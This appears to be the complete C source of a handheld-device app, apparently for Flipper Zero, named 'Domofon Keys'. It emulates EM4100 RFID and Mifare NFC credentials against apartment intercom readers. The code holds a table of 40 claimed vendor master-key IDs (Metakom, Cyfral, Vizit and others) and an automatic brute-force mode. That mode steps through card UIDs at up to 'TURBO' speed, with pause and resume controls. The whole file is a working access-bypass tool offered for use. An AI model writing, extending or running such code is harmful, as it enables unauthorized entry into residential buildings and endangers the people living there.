/* Domofon Keys - intercom master keys and automatic UID brute force.
 *
 * RFID: EM4100 emulation, one DMA entry per half carrier period:
 *       duration = 31 ticks (1 tick = 8 us), pulse = 16 on high level.
 *       Full 64-bit frame = 128 entries = 32.8 ms, looped by circular DMA.
 * NFC : Mifare UID emulation, ATQA 0x0004, SAK 0x08.
 * Auto stepping runs in the worker thread; OK pauses or resumes.
 *
 * NFC works with both the old and the new NFC HAL; if no HAL header is
 * present at all, NFC is disabled automatically and the app still builds.
 */

#include <furi.h>
#include <furi_hal.h>
#include <furi_hal_rfid.h>
#include <gui/gui.h>
#include <notification/notification.h>
#include <notification/notification_messages.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define USE_NFC 1

#if USE_NFC && __has_include(<furi_hal_nfc.h>)
#include <furi_hal_nfc.h>
#define HAVE_NFC 1
#endif

#if defined(HAVE_NFC) && defined(FURI_HAL_NFC_CARRIER_HZ)
#define NFC_NEW_HAL 1
#endif

#if !defined(HAVE_NFC)
#undef USE_NFC
#define USE_NFC 0
#endif

#define KEY_COUNT 40
#define EM_BITS 64
#define EM_HALF_TICKS 32
#define EM_HIGH_TICKS 16
#define EM_PERIODS (EM_BITS * 2)
#define SPEED_COUNT 4

typedef enum {
    ScreenMenu,
    ScreenRfid,
    ScreenNfc,
} Screen;

typedef enum {
    KindKeys,
    KindBrute,
} Kind;

typedef struct {
    const char* name;
    uint8_t id[5];
} Key;

static const Key keys[KEY_COUNT] = {
    {"Metakom",       {0x01, 0x00, 0x00, 0x00, 0x00}},
    {"Metakom 2",     {0x00, 0x00, 0x00, 0x00, 0x01}},
    {"Metakom-M",     {0x0E, 0x00, 0x00, 0x00, 0x00}},
    {"Metakom-S",     {0x01, 0x00, 0x00, 0x00, 0x01}},
    {"Tagan",         {0x02, 0x00, 0x00, 0x00, 0x00}},
    {"Tagan 2",       {0x02, 0x00, 0x00, 0x00, 0x01}},
    {"Factorial",     {0x03, 0x00, 0x00, 0x00, 0x00}},
    {"Factorial 2",   {0x03, 0x00, 0x00, 0x00, 0x01}},
    {"StroyMaster",   {0x04, 0x00, 0x00, 0x00, 0x00}},
    {"Key-Service",   {0x05, 0x00, 0x00, 0x00, 0x00}},
    {"Key-Service 2", {0x05, 0x00, 0x00, 0x00, 0x01}},
    {"Elite",         {0x06, 0x00, 0x00, 0x00, 0x00}},
    {"Real",          {0x07, 0x00, 0x00, 0x00, 0x00}},
    {"Cyfral",        {0x08, 0x00, 0x00, 0x00, 0x00}},
    {"Cyfral 2",      {0x08, 0x00, 0x00, 0x00, 0x01}},
    {"Comax",         {0x09, 0x00, 0x00, 0x00, 0x00}},
    {"Vizit",         {0x0A, 0x00, 0x00, 0x00, 0x00}},
    {"Vizit 2",       {0x0A, 0x00, 0x00, 0x00, 0x01}},
    {"Tekom",         {0x0B, 0x00, 0x00, 0x00, 0x00}},
    {"Solo",          {0x0C, 0x00, 0x00, 0x00, 0x00}},
    {"Rainmann",      {0x0D, 0x00, 0x00, 0x00, 0x00}},
    {"Rainmann 2",    {0x0D, 0x00, 0x00, 0x00, 0x01}},
    {"Service 0F",    {0x0F, 0x00, 0x00, 0x00, 0x00}},
    {"Service 10",    {0x10, 0x00, 0x00, 0x00, 0x00}},
    {"Service 20",    {0x20, 0x00, 0x00, 0x00, 0x00}},
    {"Barrier",       {0x30, 0x00, 0x00, 0x00, 0x00}},
    {"Blokpost",      {0x31, 0x00, 0x00, 0x00, 0x00}},
    {"Raduga",        {0x32, 0x00, 0x00, 0x00, 0x00}},
    {"Pulsar",        {0x33, 0x00, 0x00, 0x00, 0x00}},
    {"Neva",          {0x34, 0x00, 0x00, 0x00, 0x00}},
    {"Baikal",        {0x35, 0x00, 0x00, 0x00, 0x00}},
    {"Elektron",      {0x36, 0x00, 0x00, 0x00, 0x00}},
    {"SKUD",          {0x37, 0x00, 0x00, 0x00, 0x00}},
    {"Gamma",         {0x38, 0x00, 0x00, 0x00, 0x00}},
    {"All zero",      {0x00, 0x00, 0x00, 0x00, 0x00}},
    {"All FF",        {0xFF, 0xFF, 0xFF, 0xFF, 0xFF}},
    {"Pattern 1",     {0x01, 0x02, 0x03, 0x04, 0x05}},
    {"Pattern 2",     {0x0A, 0x0B, 0x0C, 0x0D, 0x0E}},
    {"Pattern 3",     {0xA0, 0xA1, 0xA2, 0xA3, 0xA4}},
    {"Pattern 4",     {0xFE, 0xED, 0xFA, 0xCE, 0x01}},
};

static const char* speed_labels[SPEED_COUNT] = {"SLOW", "NORM", "FAST", "TURBO"};
static const uint16_t speed_ms[SPEED_COUNT] = {500, 300, 180, 110};

typedef struct {
    Gui* gui;
    ViewPort* view_port;
    FuriMutex* mutex;
    NotificationApp* notification;
    FuriThread* thread;
    volatile bool running;
    volatile bool exiting;
    Screen screen;
    uint8_t cursor;
    uint8_t index;
    Kind kind;
    bool auto_step;
    uint8_t speed;
    uint32_t counter;
    uint8_t id[5];
    uint8_t uid[4];
    uint32_t em_dur[EM_PERIODS];
    uint32_t em_pulse[EM_PERIODS];
} App;

/* ---------- EM4100 frame ---------- */

/* 9 header bits, 10 nibbles (high first) each closed by a parity bit that
 * makes the number of ones odd, 4 column parity bits, stop bit 0. */
static uint64_t em_encode(const uint8_t id[5]) {
    uint64_t f = 0;

    for(uint8_t i = 0; i < 9; i++) f = (f << 1) | 1;

    for(uint8_t b = 0; b < 5; b++) {
        for(uint8_t half = 0; half < 2; half++) {
            uint8_t nib = half ? (uint8_t)(id[b] & 0x0F) : (uint8_t)(id[b] >> 4);
            uint8_t ones = 0;

            for(uint8_t k = 0; k < 4; k++) {
                uint8_t bit = (nib >> (3 - k)) & 1;
                ones += bit;
                f = (f << 1) | bit;
            }
            f = (f << 1) | (ones & 1);
        }
    }

    for(uint8_t c = 0; c < 4; c++) {
        uint8_t ones = 0;
        for(uint8_t r = 0; r < 10; r++) {
            ones += (f >> (58 - r * 5 - c)) & 1;
        }
        f = (f << 1) | (ones & 1);
    }

    f = (f << 1) | 0;
    return f;
}

static void em_build(App* app) {
    uint64_t frame = em_encode(app->id);
    uint32_t n = 0;

    for(uint8_t bit = 0; bit < EM_BITS; bit++) {
        bool level = (frame >> (EM_BITS - 1 - bit)) & 1;

        for(uint8_t half = 0; half < 2; half++) {
            bool on = (half == 0) ? level : !level;

            app->em_dur[n] = EM_HALF_TICKS - 1;
            app->em_pulse[n] = on ? EM_HIGH_TICKS : 0;
            n++;
        }
    }
}

static void rfid_dma_callback(bool half, void* context) {
    UNUSED(half);
    UNUSED(context);
}

static void rfid_apply(App* app) {
    furi_hal_rfid_tim_emulate_dma_stop();
    em_build(app);
    furi_hal_rfid_tim_emulate_dma_start(
        app->em_dur, app->em_pulse, EM_PERIODS, rfid_dma_callback, app);
}

/* ---------- NFC ---------- */

#if USE_NFC
static void nfc_apply(App* app) {
#ifdef NFC_NEW_HAL
    static uint8_t atqa[2] = {0x04, 0x00};

    furi_hal_nfc_iso14443a_listener_set_col_res_data(app->uid, 4, atqa, 0x08);
    furi_hal_nfc_listener_idle();
    furi_hal_nfc_listener_enable_rx();
#else
    FuriHalNfcDevData data;

    memset(&data, 0, sizeof(data));
    data.uid_len = 4;
    memcpy(data.uid, app->uid, 4);
    data.atqa[0] = 0x04;
    data.atqa[1] = 0x00;
    data.sak = 0x08;

    furi_hal_nfc_listen_stop();
    furi_hal_nfc_listen_start(&data);
#endif
}

static void nfc_begin(void) {
#ifdef NFC_NEW_HAL
    furi_hal_nfc_acquire();
    furi_hal_nfc_low_power_mode_stop();
    furi_hal_nfc_set_mode(FuriHalNfcModeListener, FuriHalNfcTechIso14443a);
#else
    furi_hal_nfc_init();
#endif
}

static void nfc_end(void) {
#ifdef NFC_NEW_HAL
    furi_hal_nfc_listener_sleep();
    furi_hal_nfc_low_power_mode_start();
    furi_hal_nfc_release();
#else
    furi_hal_nfc_listen_stop();
    furi_hal_nfc_sleep();
#endif
}
#endif

/* ---------- stepping ---------- */

static void step_once(App* app) {
    if(app->screen == ScreenRfid) {
        if(app->kind == KindKeys) {
            app->index = (app->index + 1) % KEY_COUNT;
            memcpy(app->id, keys[app->index].id, 5);
        } else {
            for(int8_t i = 4; i >= 0; i--) {
                if(++app->id[i]) break;
            }
        }
        rfid_apply(app);
    }
#if USE_NFC
    else {
        if(app->kind == KindKeys) {
            app->index = (app->index + 1) % KEY_COUNT;
            app->uid[0] = keys[app->index].id[0];
            app->uid[1] = keys[app->index].id[1];
            app->uid[2] = keys[app->index].id[2];
            app->uid[3] = keys[app->index].id[3];
        } else {
            for(int8_t i = 3; i >= 0; i--) {
                if(++app->uid[i]) break;
            }
        }
        nfc_apply(app);
    }
#endif
    app->counter++;
}

static int32_t emul_thread(void* ctx) {
    App* app = ctx;

    if(app->screen == ScreenRfid) {
        furi_hal_rfid_init();
        rfid_apply(app);
    }
#if USE_NFC
    else {
        nfc_begin();
        nfc_apply(app);
    }
#endif

    /* let the reader see the very first code before stepping away */
    furi_delay_ms(150);

    while(app->running) {
        uint32_t wait = speed_ms[app->speed];

        if(app->auto_step) {
            step_once(app);
            view_port_update(app->view_port);
        } else {
            wait = 50;
        }
        furi_thread_flags_wait(1, FuriFlagWaitAny, wait);
    }

    if(app->screen == ScreenRfid) {
        furi_hal_rfid_tim_emulate_dma_stop();
        furi_hal_rfid_pins_reset();
    }
#if USE_NFC
    else {
        nfc_end();
    }
#endif
    return 0;
}

/* ---------- ui ---------- */

static void draw_callback(Canvas* canvas, void* ctx) {
    App* app = ctx;
    furi_mutex_acquire(app->mutex, FuriWaitForever);

    canvas_set_color(canvas, ColorWhite);
    canvas_draw_box(canvas, 0, 0, 128, 64);
    canvas_set_color(canvas, ColorBlack);
    canvas_draw_box(canvas, 0, 0, 128, 12);
    canvas_set_color(canvas, ColorWhite);
    canvas_set_font(canvas, FontSecondary);
    canvas_draw_str(canvas, 3, 10, "DOMOFON KEYS");
    canvas_draw_frame(canvas, 112, 2, 13, 8);
    canvas_set_color(canvas, ColorBlack);

    if(app->screen == ScreenMenu) {
        const char* items[4] = {"RFID keys", "RFID brute", "NFC keys", "NFC brute"};
        for(uint8_t i = 0; i < 4; i++) {
            uint8_t y = 24 + i * 10;
            if(i == app->cursor) {
                canvas_draw_box(canvas, 2, y - 8, 124, 10);
                canvas_set_color(canvas, ColorWhite);
                canvas_draw_str(canvas, 6, y, items[i]);
                canvas_set_color(canvas, ColorBlack);
            } else {
                canvas_draw_str(canvas, 6, y, items[i]);
            }
        }
        canvas_draw_str_aligned(canvas, 125, 62, AlignRight, AlignBottom, "OK >");
        furi_mutex_release(app->mutex);
        return;
    }

    char s[24];
    bool rfid = app->screen == ScreenRfid;

    canvas_draw_str(canvas, 3, 23, app->kind == KindKeys ? keys[app->index].name : "brute");
    canvas_draw_str_aligned(canvas, 125, 23, AlignRight, AlignBottom, speed_labels[app->speed]);

    canvas_set_font(canvas, FontPrimary);
    if(rfid) {
        snprintf(
            s,
            sizeof(s),
            "%02X%02X%02X%02X%02X",
            app->id[0],
            app->id[1],
            app->id[2],
            app->id[3],
            app->id[4]);
    } else {
        snprintf(
            s, sizeof(s), "%02X%02X%02X%02X", app->uid[0], app->uid[1], app->uid[2], app->uid[3]);
    }
    canvas_draw_str_aligned(canvas, 64, 38, AlignCenter, AlignBottom, s);

    uint8_t pct = (app->kind == KindBrute) ? (rfid ? app->id[4] : app->uid[3])
                                           : (uint8_t)((app->index * 255) / (KEY_COUNT - 1));
    canvas_draw_frame(canvas, 3, 42, 122, 6);
    if(pct) canvas_draw_box(canvas, 4, 43, (uint8_t)((120 * pct) / 255), 4);

    canvas_set_font(canvas, FontSecondary);
    snprintf(s, sizeof(s), "try %lu", (unsigned long)app->counter);
    canvas_draw_str(canvas, 3, 56, s);

    canvas_draw_str(canvas, 3, 62, app->auto_step ? "OK hold" : "OK go");
    canvas_draw_str_aligned(canvas, 125, 62, AlignRight, AlignBottom, "BACK stop");

    if(app->auto_step) {
        canvas_draw_box(canvas, 96, 50, 26, 9);
        canvas_set_color(canvas, ColorWhite);
        canvas_draw_str(canvas, 99, 57, "AUTO");
    } else {
        canvas_draw_frame(canvas, 96, 50, 26, 9);
        canvas_draw_str(canvas, 99, 57, "HOLD");
    }

    furi_mutex_release(app->mutex);
}

/* ---------- control ---------- */

static void stop_emul(App* app) {
    if(!app->running) return;
    app->running = false;
    furi_thread_flags_set(furi_thread_get_id(app->thread), 1);
    furi_thread_join(app->thread);
    furi_thread_free(app->thread);
    app->thread = NULL;
    notification_message(app->notification, &sequence_blink_stop);
}

static void start_emul(App* app) {
    app->counter = 0;
    app->index = 0;
    app->auto_step = true;
    if(app->kind == KindKeys) {
        memcpy(app->id, keys[0].id, 5);
        memcpy(app->uid, keys[0].id, 4);
    } else {
        memset(app->id, 0, 5);
        memset(app->uid, 0, 4);
    }
    app->running = true;
    app->thread = furi_thread_alloc_ex("DomofonEmul", 3072, emul_thread, app);
    furi_thread_start(app->thread);
    notification_message(app->notification, &sequence_blink_start_blue);
}

static void input_callback(InputEvent* event, void* ctx) {
    App* app = ctx;
    if(event->type != InputTypeShort && event->type != InputTypeRepeat) return;

    furi_mutex_acquire(app->mutex, FuriWaitForever);

    if(app->screen == ScreenMenu) {
        if(event->key == InputKeyUp) {
            app->cursor = (app->cursor + 3) % 4;
        } else if(event->key == InputKeyDown) {
            app->cursor = (app->cursor + 1) % 4;
        } else if(event->key == InputKeyOk) {
            app->kind = (app->cursor == 0 || app->cursor == 2) ? KindKeys : KindBrute;
            app->screen = (app->cursor < 2) ? ScreenRfid : ScreenNfc;
            furi_mutex_release(app->mutex);
            start_emul(app);
            view_port_update(app->view_port);
            return;
        } else if(event->key == InputKeyBack) {
            app->exiting = true;
        }
    } else {
        if(event->key == InputKeyBack) {
            furi_mutex_release(app->mutex);
            stop_emul(app);
            app->screen = ScreenMenu;
            view_port_update(app->view_port);
            return;
        }
        if(event->key == InputKeyOk) {
            app->auto_step = !app->auto_step;
            if(!app->auto_step) {
                step_once(app);
            }
        } else if(event->key == InputKeyUp) {
            app->speed = (app->speed + 1) % SPEED_COUNT;
        } else if(event->key == InputKeyDown) {
            app->speed = (app->speed + SPEED_COUNT - 1) % SPEED_COUNT;
        }
    }

    furi_mutex_release(app->mutex);
    view_port_update(app->view_port);
}

/* ---------- entry ---------- */

int32_t domofon_app(void* p) {
    UNUSED(p);

    App* app = malloc(sizeof(App));
    if(!app) return -1;
    memset(app, 0, sizeof(App));

    app->mutex = furi_mutex_alloc(FuriMutexTypeNormal);
    app->notification = furi_record_open(RECORD_NOTIFICATION);
    app->screen = ScreenMenu;
    app->speed = 2;

    app->view_port = view_port_alloc();
    view_port_draw_callback_set(app->view_port, draw_callback, app);
    view_port_input_callback_set(app->view_port, input_callback, app);

    app->gui = furi_record_open(RECORD_GUI);
    gui_add_view_port(app->gui, app->view_port, GuiLayerFullscreen);

    while(!app->exiting) {
        furi_delay_ms(50);
    }

    stop_emul(app);
    gui_remove_view_port(app->gui, app->view_port);
    view_port_free(app->view_port);
    furi_record_close(RECORD_GUI);
    furi_record_close(RECORD_NOTIFICATION);
    furi_mutex_free(app->mutex);
    free(app);
    return 0;
}
